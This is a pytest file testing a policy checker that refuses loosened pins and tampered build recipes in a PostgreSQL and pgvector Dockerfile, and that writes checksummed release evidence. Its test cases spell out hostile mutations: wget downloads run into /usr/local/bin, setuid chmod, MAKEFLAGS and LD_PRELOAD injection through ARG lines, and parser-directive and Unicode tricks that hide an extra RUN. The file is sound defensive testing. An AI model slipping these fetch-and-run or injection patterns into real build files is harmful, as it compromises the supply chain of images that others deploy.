"""The Dockerfile pin policy and the release evidence written from it."""

from __future__ import annotations

import hashlib
import json
import re
import shutil
import subprocess
from pathlib import Path

import pytest

import image_inputs
from policy import PolicyError


ROOT = Path(__file__).resolve().parents[1]
DOCKERFILE = (ROOT / "Dockerfile").read_text()


def test_the_repository_dockerfile_passes() -> None:
    inputs = image_inputs.check(ROOT)
    assert inputs.base_repository == "postgres"
    assert inputs.base_tag == "18-alpine"
    assert inputs.pgvector_version.startswith("v0.8.")


@pytest.mark.parametrize(
    ("old", "new", "message"),
    [
        ("postgres:18-alpine@sha256:", "postgres:18@sha256:", "Alpine"),
        ("postgres:18-alpine@sha256:", "postgres:17-alpine@sha256:", "PostgreSQL 18"),
        ("postgres:18-alpine@sha256:", "postgres:19-alpine@sha256:", "PostgreSQL 18"),
        ("postgres:18-alpine@sha256:", "pgvector/pgvector:18-alpine@sha256:", "official postgres"),
        ("FROM postgres:18-alpine@sha256:", "FROM postgres:18-alpine #sha256:", "FROM must pin"),
        ("ARG PGVECTOR_VERSION=v0.8.7", "ARG PGVECTOR_VERSION=master", "release tag"),
        ("ARG PGVECTOR_COMMIT=f37c13f68b57d2c3472b2214fbcff699d6d34876", "ARG PGVECTOR_COMMIT=f37c13f", "40-character"),
    ],
)
def test_a_loosened_pin_is_refused(old: str, new: str, message: str) -> None:
    assert old in DOCKERFILE
    with pytest.raises(PolicyError, match=message):
        image_inputs.parse(DOCKERFILE.replace(old, new))


def test_a_second_stage_is_refused() -> None:
    with pytest.raises(PolicyError, match="one stage"):
        image_inputs.parse(DOCKERFILE.replace("\nFROM postgres", "\nFROM alpine:3.24@sha256:" + "0" * 64 + "\nFROM postgres", 1))


@pytest.mark.parametrize(
    ("old", "message"),
    [
        ('test "$(git -C /tmp/pgvector rev-parse HEAD)" = "${PGVECTOR_COMMIT}"', "verified against PGVECTOR_COMMIT"),
        ('OPTFLAGS=""', "march=native"),
        ("apk del --no-network .pgvector-build-deps", "removed in the same layer"),
        ("rm -rf /tmp/pgvector", "source is removed"),
        ("install -D -m 0644 /tmp/pgvector/LICENSE /usr/local/share/licenses/pgvector/LICENSE", "license ships"),
    ],
)
def test_a_weakened_build_recipe_is_refused(old: str, message: str) -> None:
    assert old in DOCKERFILE
    with pytest.raises(PolicyError, match=message):
        image_inputs.check_build_recipe(DOCKERFILE.replace(old, "true"))


def test_the_flt16_workaround_of_1_0_0_is_refused_for_0_8() -> None:
    # main builds pgvector v1.0.0 with it; this line's 0.8.7 compiles without.
    with pytest.raises(PolicyError, match=r"issue 1087 in v1\.0\.0 only"):
        image_inputs.check_build_recipe(DOCKERFILE.replace('OPTFLAGS=""', 'OPTFLAGS="" PG_CPPFLAGS="-DFLT16_MAX=__FLT16_MAX__"'))


def test_pg_cflags_is_refused() -> None:
    # PG_CFLAGS on the make command line replaces pgvector's own flags instead of adding to them.
    with pytest.raises(PolicyError, match="PG_CFLAGS"):
        image_inputs.check_build_recipe(DOCKERFILE.replace('OPTFLAGS=""', 'OPTFLAGS="" PG_CFLAGS=-O0'))


def test_a_second_run_layer_is_refused() -> None:
    with pytest.raises(PolicyError, match="exactly one RUN"):
        image_inputs.check_build_recipe(DOCKERFILE + "\nRUN apk del git\n")


@pytest.mark.parametrize(
    "added",
    [
        "ENV PGDATA=/tmp/elsewhere",
        "env PGDATA=/tmp/elsewhere",
        "COPY --from=alpine:latest /bin/busybox /usr/local/bin/extra",
        "run apk add --no-cache curl",
        'ENTRYPOINT ["/bin/sh"]',
        "USER root",
        "ADD https://example.com/x.sql /docker-entrypoint-initdb.d/",
        "from alpine:latest as x",
        "ARG SOMETHING_ELSE=1",
    ],
)
def test_an_added_instruction_is_refused(added: str) -> None:
    with pytest.raises(PolicyError):
        image_inputs.check_build_recipe(DOCKERFILE + "\n" + added + "\n")


@pytest.mark.parametrize(
    ("old", "new"),
    [
        ("git build-base clang22 llvm22", "git build-base clang22 llvm22 curl bash"),
        ("&& rm -rf /tmp/pgvector", "&& sed -i s/a/b/ /usr/local/bin/docker-entrypoint.sh && rm -rf /tmp/pgvector"),
        ("&& make -C /tmp/pgvector install", "&& make -C /tmp/pgvector install || true"),
        ("&& make -C /tmp/pgvector install", "&& make -C /tmp/pgvector install; chmod 777 /"),
    ],
)
def test_a_run_that_does_more_than_build_pgvector_is_refused(old: str, new: str) -> None:
    assert old in DOCKERFILE
    with pytest.raises(PolicyError):
        image_inputs.check_build_recipe(DOCKERFILE.replace(old, new))


def _with_step(step: str) -> str:
    """The real Dockerfile with one more `&&` step before the toolchain is removed."""
    old = "    && apk del --no-network"
    assert old in DOCKERFILE
    return DOCKERFILE.replace(old, f"    && {step} \\\n{old}")


@pytest.mark.parametrize(
    "step",
    [
        # The five the 100x judge got through (finding F4).
        'test -z "$(wget -q -O /usr/local/bin/extra https://example.com/extra)"',
        "rm -rf /tmp/pgvector & wget -q -O /usr/local/bin/extra https://example.com/extra",
        "git clone https://example.com/other.git /usr/local/lib/other",
        "install -m 4755 /bin/busybox /usr/local/bin/extra",
        "test -n x > /docker-entrypoint-initdb.d/x.sql",
        # Substitution, separators, redirects, here-documents.
        "echo `id`",
        "echo $(id)",
        "true; wget https://example.com/x",
        "true | sh",
        "true || true",
        "cat <<EOF",
        "test -n x >> /docker-entrypoint-initdb.d/x.sql",
        "echo x | tee /docker-entrypoint-initdb.d/x.sql",
        "(wget https://example.com/x)",
        # Another program, or this one with a prefix or a wrapper.
        "X=1 make -C /tmp/pgvector install",
        "sh -c 'wget https://example.com/x'",
        "eval wget",
        "chmod u+s /bin/busybox",
        "chmod 4755 /bin/busybox",
        "wget https://example.com/x",
        "apk add --no-cache curl",
    ],
)
def test_an_extra_step_in_the_run_is_refused_with_its_line_and_rule(step: str) -> None:
    with pytest.raises(PolicyError, match=r"Dockerfile:\d+: (the RUN has 9 steps|RUN step \d+ must be exactly)"):
        image_inputs.check_build_recipe(_with_step(step))


@pytest.mark.parametrize(
    ("old", "new"),
    [
        ("https://github.com/pgvector/pgvector.git", "https://example.com/pgvector.git"),
        ('= "${PGVECTOR_COMMIT}"', '= "0000000000000000000000000000000000000000"'),
        ("--depth 1 ", ""),
        ("rm -rf /tmp/pgvector", "rm -rf /tmp/pgvector /usr"),
        ("make -C /tmp/pgvector install", "make -C /tmp/pgvector install DESTDIR=/"),
        ("/usr/local/share/licenses/pgvector/LICENSE", "/usr/local/bin/LICENSE"),
        ("&& rm -rf", "&&  rm -rf"),
        ("&& rm -rf /tmp/pgvector", "&&rm -rf /tmp/pgvector"),
    ],
)
def test_a_changed_step_in_the_run_is_refused(old: str, new: str) -> None:
    assert old in DOCKERFILE
    with pytest.raises(PolicyError, match=r"Dockerfile:\d+: "):
        image_inputs.check_build_recipe(DOCKERFILE.replace(old, new, 1))


def test_a_missing_step_in_the_run_is_refused() -> None:
    with pytest.raises(PolicyError, match=r"Dockerfile:\d+: RUN step \d+ must be exactly"):
        image_inputs.check_build_recipe(DOCKERFILE.replace("    && install -D -m 0644", "    && true && install -D -m 0644"))
    with pytest.raises(PolicyError, match=r"Dockerfile:\d+: build tools are removed"):
        image_inputs.check_build_recipe(DOCKERFILE.replace(" \\\n    && apk del --no-network .pgvector-build-deps", ""))


def test_the_error_names_the_line_of_the_run() -> None:
    line = next(number for number, text in enumerate(DOCKERFILE.splitlines(), 1) if text.startswith("RUN "))
    with pytest.raises(PolicyError, match=rf"^Dockerfile:{line}: "):
        image_inputs.check_build_recipe(_with_step("wget https://example.com/x"))


def test_a_heredoc_run_is_refused() -> None:
    heredoc = (
        DOCKERFILE[: DOCKERFILE.index("RUN ")] + "RUN <<EOF\nwget https://example.com/x\nEOF\n" + DOCKERFILE[DOCKERFILE.index("ARG BUILD_DATE") :]
    )
    with pytest.raises(PolicyError, match=r"Dockerfile:\d+: "):
        image_inputs.check_build_recipe(heredoc)


def test_comments_between_continued_lines_change_nothing() -> None:
    commented = DOCKERFILE.replace("    && make -C /tmp/pgvector install", "    # a note\n\n    && make -C /tmp/pgvector install")
    assert commented != DOCKERFILE
    image_inputs.check_build_recipe(commented)
    hidden = DOCKERFILE.replace(
        "    && make -C /tmp/pgvector install",
        "    # a note\n    && wget https://example.com/x \\\n    # another\n    && make -C /tmp/pgvector install",
    )
    with pytest.raises(PolicyError, match=r"Dockerfile:\d+: "):
        image_inputs.check_build_recipe(hidden)
    with pytest.raises(PolicyError, match=r"Dockerfile:\d+: "):
        image_inputs.check_build_recipe(DOCKERFILE.replace("    && rm -rf /tmp/pgvector \\", "    && rm -rf /tmp/pgvector # && true \\"))


@pytest.mark.parametrize(
    ("added", "rule"),
    [
        ("RUN apk add --no-cache curl", "exactly one RUN"),
        ("COPY --from=alpine:latest /bin/busybox /usr/local/bin/extra", "may use only"),
        ("ADD https://example.com/x.sql /docker-entrypoint-initdb.d/x.sql", "may use only"),
        ("USER root", "may use only"),
        ('SHELL ["/bin/sh", "-c"]', "may use only"),
        ("ONBUILD RUN wget https://example.com/x", "may use only"),
        ("FROM alpine:3.24@sha256:" + "0" * 64, "one stage"),
        ('CMD ["sh"]', "may use only"),
        ("HEALTHCHECK NONE", "may use only"),
        ("EXPOSE 22", "may use only"),
        ("VOLUME /data", "may use only"),
    ],
)
def test_an_added_instruction_names_its_line_and_rule(added: str, rule: str) -> None:
    lines = len(DOCKERFILE.splitlines()) + 2
    with pytest.raises(PolicyError, match=rf"^Dockerfile:{lines}: .*{rule}"):
        image_inputs.check_build_recipe(DOCKERFILE + "\n" + added + "\n")


GOOD_COMMIT = "ARG PGVECTOR_COMMIT=f37c13f68b57d2c3472b2214fbcff699d6d34876"
BAD_COMMIT = "f" * 40
ONE_LINE_RUN = re.sub(r" \\\n\s+(&&)", r" \1", DOCKERFILE)


def _everything_refused(dockerfile: str) -> None:
    """Every entry point the release and CI use: the pins, the recipe, and the whole check."""
    with pytest.raises(PolicyError):
        image_inputs.check_build_recipe(dockerfile)
    with pytest.raises(PolicyError):
        image_inputs.check(ROOT, dockerfile)


@pytest.mark.parametrize(
    "mutated",
    [
        # Every ARG is in the RUN's environment, so a second name on one ARG is a command for make.
        DOCKERFILE.replace("ARG PGVECTOR_VERSION=v0.8.7\n", "ARG PGVECTOR_VERSION=v0.8.7\nARG VERSION=1 MAKEFLAGS=--eval=$(shell id)\n"),
        DOCKERFILE.replace(GOOD_COMMIT, GOOD_COMMIT + "\nARG BUILD_DATE=1 PATH=/tmp/x"),
        DOCKERFILE.replace(GOOD_COMMIT, GOOD_COMMIT + "\nARG VERSION LD_PRELOAD=/x.so"),
        DOCKERFILE.replace("\nARG BUILD_DATE\n", "\nARG BUILD_DATE=1\n"),
        DOCKERFILE.replace("\nARG VCS_REF\n", "\nARG VCS_REF\nARG BUILD_DATE\n"),
        # BuildKit reads these as ARG instructions; a case-sensitive, column-0 regex did not.
        DOCKERFILE.replace(GOOD_COMMIT, GOOD_COMMIT + f"\narg PGVECTOR_COMMIT={BAD_COMMIT}"),
        DOCKERFILE.replace(GOOD_COMMIT, GOOD_COMMIT + f"\n  ARG PGVECTOR_COMMIT={BAD_COMMIT}"),
        DOCKERFILE.replace(GOOD_COMMIT, GOOD_COMMIT + f'\nARG  PGVECTOR_COMMIT="{BAD_COMMIT}" X=1'),
        DOCKERFILE.replace(GOOD_COMMIT, GOOD_COMMIT + f"\n\tARG\tPGVECTOR_COMMIT={BAD_COMMIT}"),
        # A wrong pin before the RUN and the right one after it: the RUN used the first.
        DOCKERFILE.replace(GOOD_COMMIT, f"ARG PGVECTOR_COMMIT={BAD_COMMIT}").replace("ARG BUILD_DATE\n", f"ARG BUILD_DATE\n{GOOD_COMMIT}\n"),
        DOCKERFILE.replace("ARG BUILD_DATE\n", "ARG BUILD_DATE\nARG PGVECTOR_VERSION=v9.9.9\n"),
        # A pin set again after the RUN, or twice before it.
        DOCKERFILE + f"\n{GOOD_COMMIT}\n",
        DOCKERFILE.replace(GOOD_COMMIT, GOOD_COMMIT + "\n" + GOOD_COMMIT),
        # The pins, the RUN and the labels in another order.
        DOCKERFILE.replace("ARG BUILD_DATE\nARG VCS_REF\nARG VERSION\n", ""),
        DOCKERFILE.replace(f"{GOOD_COMMIT}\n", "")
        .replace("ARG PGVECTOR_VERSION=v0.8.7\n", f"ARG PGVECTOR_VERSION=v0.8.7\n{GOOD_COMMIT}\n", 1)
        .replace("ARG PGVECTOR_VERSION=v0.8.7\n", "", 1),
        DOCKERFILE.replace("ARG PGVECTOR_VERSION=v0.8.7\n", "RUN true\nARG PGVECTOR_VERSION=v0.8.7\n"),
        DOCKERFILE.replace("\nFROM postgres", "\nARG VERSION=1\nFROM postgres", 1),
        DOCKERFILE.split("\nLABEL ")[0] + "\n",
        DOCKERFILE + '\nLABEL evil="1"\n',
        DOCKERFILE.replace("io.groovemap.pgvector.commit=", "io.groovemap.other="),
    ],
    ids=lambda text: str(abs(hash(text)))[:6],
)
def test_the_whole_file_is_an_allowlist(mutated: str) -> None:
    assert mutated != DOCKERFILE
    _everything_refused(mutated)


@pytest.mark.parametrize(
    "mutated",
    [
        # `# escape=` on line 2 is still a parser directive: BuildKit then continues lines on a backtick, not a
        # backslash, so `ARG BUILD_DATE=\` is a line of its own and `RUN id` a second RUN that this parser joined.
        ONE_LINE_RUN.replace("\n#\n", "\n# escape=`\n#\n", 1).replace("ARG BUILD_DATE\n", "ARG BUILD_DATE=\\\nRUN id\n"),
        DOCKERFILE.replace("\n#\n", "\n# escape=`\n#\n", 1),
        DOCKERFILE.replace("\n#\n", "\n#escape=`\n#\n", 1),
        DOCKERFILE.replace("\n#\n", "\n#   ESCAPE  =  `\n#\n", 1),
        DOCKERFILE.replace("\n#\n", "\n# check=skip=all\n#\n", 1),
        DOCKERFILE.replace("\n#\n", "\n# syntax=docker/dockerfile:1\n#\n", 1),
        DOCKERFILE.replace("\n#\n", "\n# syntax=docker/dockerfile:1\n#\n", 1).replace("# syntax=docker/dockerfile:1@", "# syntax=x@", 1),
        DOCKERFILE.replace("\n# GrooveMap PostgreSQL", "\n# SYNTAX=evil/frontend\n# GrooveMap PostgreSQL", 1),
        "# escape=`\n" + DOCKERFILE,
        "# check=skip=all\n" + DOCKERFILE,
        "#syntax=docker/dockerfile:1\n" + DOCKERFILE.split("\n", 1)[1],
        DOCKERFILE.replace("# syntax=docker/dockerfile:1@", "#  syntax=docker/dockerfile:1@", 1),
        DOCKERFILE + "\n# syntax=docker/dockerfile:1\n",
        # Where a line ends, and what separates words.
        DOCKERFILE.replace("\n", "\r\n"),
        DOCKERFILE.replace("ARG BUILD_DATE\n", "ARG BUILD_DATE=\x0bRUN id\n"),
        DOCKERFILE.replace("ARG BUILD_DATE\n", "# x\u2028RUN id\nARG BUILD_DATE\n"),
        DOCKERFILE.replace("ARG BUILD_DATE\n", "# x\rRUN id\nARG BUILD_DATE\n"),
        DOCKERFILE.replace("ARG BUILD_DATE\n", "# x\x0cRUN id\nARG BUILD_DATE\n"),
        DOCKERFILE.replace("ARG BUILD_DATE\n", "# x\x85RUN id\nARG BUILD_DATE\n"),
        "\ufeff" + DOCKERFILE,
        DOCKERFILE.replace("ARG BUILD_DATE\n", "ARG BUILD_DATE=\\\u00a0\nRUN id\n"),
        DOCKERFILE.replace("ARG BUILD_DATE\n", "ARG BUILD_DATE=\\\u2003\nRUN id\n"),
        DOCKERFILE.replace("ARG BUILD_DATE\n", "ARG BUILD_DATE=\\\u3000\nRUN id\n"),
        DOCKERFILE.replace("io.groovemap.pgvector.commit=", "io.groovemap.pgvector.commit=\\\u00a0\n", 1),
        DOCKERFILE.replace("ARG VCS_REF\n", "ARG VCS_REF\u200b\n"),
        DOCKERFILE.replace("ARG BUILD_DATE\n", "ARG BUILD_DATE=\\\\\nRUN id\n"),
    ],
    ids=lambda text: str(abs(hash(text)))[:6],
)
def test_text_that_buildkit_and_this_check_could_read_differently_is_refused(mutated: str) -> None:
    assert mutated != DOCKERFILE
    _everything_refused(mutated)


@pytest.mark.parametrize(
    "text",
    [
        # BuildKit drops the comment up to the LF, and the commit check with it; text mode showed this check both.
        DOCKERFILE.replace('    && test "$(git', '    # note\r    && test "$(git').encode(),
        DOCKERFILE.replace("\n", "\r\n").encode(),
    ],
    ids=["lone-cr", "crlf"],
)
def test_a_carriage_return_in_the_file_on_disk_is_refused(tmp_path: Path, text: bytes) -> None:
    root = _copy_repo(tmp_path)
    assert b"\r" in text
    (root / "Dockerfile").write_bytes(text)
    with pytest.raises(PolicyError, match=r"^Dockerfile:\d+: U\+000D is not allowed"):
        image_inputs.check(root)


def test_a_dockerfile_that_is_not_utf_8_is_refused(tmp_path: Path) -> None:
    root = _copy_repo(tmp_path)
    (root / "Dockerfile").write_bytes(b"# \xff\n" + DOCKERFILE.encode())
    with pytest.raises(PolicyError, match="not UTF-8"):
        image_inputs.check(root)


def test_the_pins_are_read_by_the_parser_the_recipe_uses() -> None:
    doubled = DOCKERFILE.replace(GOOD_COMMIT, GOOD_COMMIT + f"\narg PGVECTOR_COMMIT={BAD_COMMIT}")
    with pytest.raises(PolicyError, match="exactly one `ARG PGVECTOR_COMMIT="):
        image_inputs.parse(doubled)
    assert image_inputs.parse(DOCKERFILE).pgvector_commit == GOOD_COMMIT.removeprefix("ARG PGVECTOR_COMMIT=")


def test_an_arg_named_with_a_second_name_says_so() -> None:
    with pytest.raises(PolicyError, match=r"^Dockerfile:\d+: an ARG is one NAME or NAME=value"):
        image_inputs.check_build_recipe(DOCKERFILE.replace(GOOD_COMMIT, GOOD_COMMIT + "\nARG VERSION=1 MAKEFLAGS=x"))


def test_a_dependabot_from_bump_still_passes() -> None:
    bumped = DOCKERFILE.replace(image_inputs.parse(DOCKERFILE).base_digest, "0" * 64)
    assert image_inputs.check(ROOT, bumped).base_digest == "0" * 64


VERSION_LABEL = 'io.groovemap.pgvector.version="${PGVECTOR_VERSION}"'
COMMIT_LABEL = 'io.groovemap.pgvector.commit="${PGVECTOR_COMMIT}"'


@pytest.mark.parametrize(
    ("old", "new"),
    [
        # A written-out value: another release or commit, and the pinned ones, which the next bump would leave behind.
        (COMMIT_LABEL, f'io.groovemap.pgvector.commit="{"f" * 40}"'),
        (COMMIT_LABEL, f'io.groovemap.pgvector.commit="{image_inputs.parse(DOCKERFILE).pgvector_commit}"'),
        (VERSION_LABEL, 'io.groovemap.pgvector.version="v0.0.1"'),
        (VERSION_LABEL, f"io.groovemap.pgvector.version={image_inputs.parse(DOCKERFILE).pgvector_version}"),
        # Another argument, or the right one with something around it.
        (COMMIT_LABEL, 'io.groovemap.pgvector.commit="${VCS_REF}"'),
        (COMMIT_LABEL, 'io.groovemap.pgvector.commit="${PGVECTOR_VERSION}"'),
        (COMMIT_LABEL, 'io.groovemap.pgvector.commit="${PGVECTOR_COMMIT}-x"'),
        (COMMIT_LABEL, 'io.groovemap.pgvector.commit="${PGVECTOR_COMMIT:+other}"'),
        # BuildKit does not expand these, so the image would carry the text itself.
        (COMMIT_LABEL, "io.groovemap.pgvector.commit='${PGVECTOR_COMMIT}'"),
        (COMMIT_LABEL, 'io.groovemap.pgvector.commit="\\${PGVECTOR_COMMIT}"'),
        (COMMIT_LABEL, "io.groovemap.pgvector.commit='${PGVECTOR_COMMIT}' org.opencontainers.image.title='" + COMMIT_LABEL + "'"),
        # No label at all.
        (" \\\n      " + COMMIT_LABEL, ""),
    ],
)
def test_a_pgvector_label_that_is_not_the_pin_is_refused(old: str, new: str) -> None:
    assert old in DOCKERFILE
    mutated = DOCKERFILE.replace(old, new)
    if new.count("image.title"):
        mutated = mutated.replace('LABEL org.opencontainers.image.title="groovemap-postgres" \\\n      ', "LABEL ")
    with pytest.raises(PolicyError, match=r"LABEL io\.groovemap\.pgvector\.(version|commit)"):
        image_inputs.check(ROOT, mutated)


@pytest.mark.parametrize("value", ['"${PGVECTOR_COMMIT}"', "${PGVECTOR_COMMIT}", '"$PGVECTOR_COMMIT"', "$PGVECTOR_COMMIT"])
def test_a_pgvector_label_may_reference_the_pin_in_any_form_buildkit_expands(value: str) -> None:
    image_inputs.check_pgvector_labels(DOCKERFILE.replace(COMMIT_LABEL, f"io.groovemap.pgvector.commit={value}"))


def test_a_lowercase_instruction_is_read_like_an_uppercase_one() -> None:
    assert ("RUN", "true") in image_inputs.instructions("# c\nrun \\\n  # inner\n  true\n")


@pytest.mark.parametrize("old", ["docker/dockerfile:1@", f"@sha256:{image_inputs.syntax(DOCKERFILE)[1]}"])
def test_a_loosened_or_missing_syntax_pin_is_refused(old: str) -> None:
    for dockerfile in (DOCKERFILE.replace(old, "", 1), DOCKERFILE.partition("\n")[2]):
        with pytest.raises(PolicyError, match="first line must pin its frontend"):
            image_inputs.check(ROOT, dockerfile)


def test_versions_carry_the_postgres_release() -> None:
    assert image_inputs.postgres_version("v18.6.0") == "18.6"
    assert image_inputs.postgres_version("18.10.3") == "18.10"
    with pytest.raises(PolicyError):
        image_inputs.postgres_version("v1.0")


def _copy_repo(tmp_path: Path, version: str = "18.6.0") -> Path:
    shutil.copy(ROOT / "Dockerfile", tmp_path / "Dockerfile")
    (tmp_path / "pyproject.toml").write_text(f'[project]\nname = "x"\nversion = "{version}"\n')
    return tmp_path


def test_the_release_version_must_match_a_pushed_tag(tmp_path: Path) -> None:
    root = _copy_repo(tmp_path)
    assert image_inputs.release_version(root) == "v18.6.0"
    assert image_inputs.release_version(root, ref_name="v18.6.0") == "v18.6.0"
    assert image_inputs.release_version(root, ref_name="main") == "v18.6.0"
    with pytest.raises(PolicyError, match="does not match"):
        image_inputs.release_version(root, ref_name="v18.6.1")


def test_release_writes_checksummed_evidence(tmp_path: Path) -> None:
    root = _copy_repo(tmp_path)
    paths = image_inputs.release("v18.6.0", root)
    assert [path.name for path in paths] == ["image-inputs.json", "THIRD_PARTY_NOTICES.json", "sbom.json"]
    record = json.loads((root / "dist/image-inputs.json").read_text())
    inputs = image_inputs.check(ROOT)
    assert record["postgres"] == "18.6"
    assert record["base_reference"] == inputs.base_reference
    assert record["pgvector_commit"] == inputs.pgvector_commit
    sbom = json.loads((root / "dist/sbom.json").read_text())
    assert sbom["bomFormat"] == "CycloneDX"
    assert {component["name"] for component in sbom["components"]} == {"docker.io/library/postgres", "pgvector"}
    notices = json.loads((root / "dist/THIRD_PARTY_NOTICES.json").read_text())
    assert all(component["license"] == "PostgreSQL" for component in notices["components"])
    for line in (root / "dist/SHA256SUMS").read_text().splitlines():
        digest, name = line.split("  ")
        assert hashlib.sha256((root / "dist" / name).read_bytes()).hexdigest() == digest
    # Deterministic: the same inputs give byte-identical evidence.
    first = (root / "dist/SHA256SUMS").read_text()
    image_inputs.release("v18.6.0", root)
    assert (root / "dist/SHA256SUMS").read_text() == first


def test_main(capsys: pytest.CaptureFixture[str], monkeypatch: pytest.MonkeyPatch, tmp_path: Path) -> None:
    assert image_inputs.main(["check"]) == 0
    assert "pgvector" in capsys.readouterr().out
    assert image_inputs.main(["base"]) == 0
    assert capsys.readouterr().out.startswith("postgres:18-alpine@sha256:")
    assert image_inputs.main([]) == 2
    assert image_inputs.main(["baseline", "no-such-ref"]) == 0
    assert capsys.readouterr().out.startswith("postgres:18-alpine@sha256:")
    capsys.readouterr()
    assert image_inputs.main(["postgres-version"]) == 0
    assert capsys.readouterr().out.strip().startswith("18.")
    root = _copy_repo(tmp_path)
    monkeypatch.setattr(image_inputs, "ROOT", root)
    monkeypatch.setattr(image_inputs, "release", lambda version, root=root: [root / "dist" / version])
    monkeypatch.delenv("GITHUB_REF_NAME", raising=False)
    assert image_inputs.main(["release"]) == 0
    assert capsys.readouterr().out.strip() == f"dist/{image_inputs.release_version(root)}"


def _git(root: Path, *args: str) -> None:
    subprocess.run(["git", "-C", str(root), *args], check=True, capture_output=True)  # noqa: S603, S607


def test_the_baseline_is_the_base_the_ref_pins(tmp_path: Path) -> None:
    root = _copy_repo(tmp_path)
    released = image_inputs.check(root).base_reference
    _git(root, "init", "-q", "-b", "main")
    _git(root, "-c", "user.name=t", "-c", "user.email=t@example.invalid", "-c", "commit.gpgsign=false", "commit", "-q", "--allow-empty", "-m", "base")
    _git(root, "add", "Dockerfile")
    _git(root, "-c", "user.name=t", "-c", "user.email=t@example.invalid", "-c", "commit.gpgsign=false", "commit", "-q", "-m", "released")
    bumped = "f" * 64
    (root / "Dockerfile").write_text((root / "Dockerfile").read_text().replace(image_inputs.check(root).base_digest, bumped))
    # A Dependabot bump is proven against the base main released, not against itself.
    assert image_inputs.baseline(root, ref="main") == released
    assert image_inputs.check(root).base_digest == bumped
    # A ref that does not exist falls back to this Dockerfile's base.
    assert image_inputs.baseline(root, ref="no-such-ref").endswith(bumped)


def test_the_default_baseline_is_the_release_18_branch(tmp_path: Path) -> None:
    root = _copy_repo(tmp_path)
    released = image_inputs.check(root).base_reference
    _git(root, "init", "-q", "-b", "release/18")
    _git(root, "add", "Dockerfile")
    _git(root, "-c", "user.name=t", "-c", "user.email=t@example.invalid", "-c", "commit.gpgsign=false", "commit", "-q", "-m", "released")
    _git(root, "update-ref", "refs/remotes/origin/release/18", "HEAD")
    (root / "Dockerfile").write_text((root / "Dockerfile").read_text().replace(image_inputs.check(root).base_digest, "f" * 64))
    assert image_inputs.baseline(root) == released
    # The proof script passes the same default to the helper.
    assert "${COLLATION_BASELINE_REF:-origin/release/18}" in (ROOT / "scripts/collation-proof.sh").read_text()


def _image(layers: list[str], **config: object) -> dict[str, object]:
    return {"RootFS": {"Layers": layers}, "Config": {"Entrypoint": ["docker-entrypoint.sh"], "Env": ["A=1"], **config}}


def test_the_base_plus_one_layer_with_new_labels_is_accepted() -> None:
    base = _image(["a", "b"], Labels=None)
    built = _image(["a", "b", "c"], Labels={"x": "y"}, Image="sha256:parent")
    assert image_inputs.compare_base(base, built).startswith("ok:")


@pytest.mark.parametrize(
    ("layers", "config", "message"),
    [
        (["a", "b"], {}, "adds 0 layers"),
        (["a", "b", "c", "d"], {}, "adds 2 layers"),
        (["a", "x", "c"], {}, "do not start with the base's"),
        (["a", "b", "c"], {"Env": ["A=1", "PGDATA=/tmp"]}, "config: Env"),
        (["a", "b", "c"], {"Entrypoint": ["/bin/sh"]}, "config: Entrypoint"),
        (["a", "b", "c"], {"User": "root"}, "config: User"),
    ],
)
def test_an_image_that_departs_from_its_base_is_refused(layers: list[str], config: dict[str, object], message: str) -> None:
    with pytest.raises(PolicyError, match=message):
        image_inputs.compare_base(_image(["a", "b"]), _image(layers, **config))


def test_compare_base_reads_inspect_files(tmp_path: Path, capsys: pytest.CaptureFixture[str]) -> None:
    (tmp_path / "base.json").write_text(json.dumps([_image(["a"])]))
    (tmp_path / "image.json").write_text(json.dumps([_image(["a", "b"])]))
    assert image_inputs.main(["compare-base", str(tmp_path / "base.json"), str(tmp_path / "image.json")]) == 0
    assert capsys.readouterr().out.startswith("ok:")


def test_the_smoke_script_compares_the_image_with_its_base() -> None:
    script = (ROOT / "scripts/smoke-image.sh").read_text()
    assert "image_inputs.py compare-base" in script


def test_pgvector_version_is_the_bare_release(capsys: pytest.CaptureFixture[str]) -> None:
    assert image_inputs.main(["pgvector-version"]) == 0
    assert capsys.readouterr().out.strip() == image_inputs.check().pgvector_version.removeprefix("v")
